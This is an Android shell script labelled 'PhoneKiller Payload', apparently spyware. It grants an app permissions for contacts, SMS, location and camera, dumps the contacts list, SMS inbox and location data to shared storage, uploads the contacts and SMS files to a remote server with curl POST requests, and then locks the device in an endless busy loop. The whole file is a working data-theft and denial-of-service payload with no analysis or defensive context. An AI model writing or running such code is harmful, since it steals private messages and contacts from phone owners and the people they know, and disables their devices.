#!/system/bin/sh

echo "[+] PhoneKiller Payload Starting"

# Get permissions
pm grant com.test.phonekiller android.permission.READ_CONTACTS
pm grant com.test.phonekiller android.permission.READ_SMS
pm grant com.test.phonekiller android.permission.ACCESS_FINE_LOCATION
pm grant com.test.phonekiller android.permission.CAMERA

# Extract data
content query --uri content://contacts/people > /sdcard/contacts.txt
content query --uri content://sms/inbox > /sdcard/sms.txt
dumpsys location > /sdcard/location.txt

# Send to server
curl -X POST -F "data=@/sdcard/contacts.txt" http://192.168.1.1:8080/capture
curl -X POST -F "data=@/sdcard/sms.txt" http://192.168.1.1:8080/capture

# Freeze
while true; do
    : $((i++))
done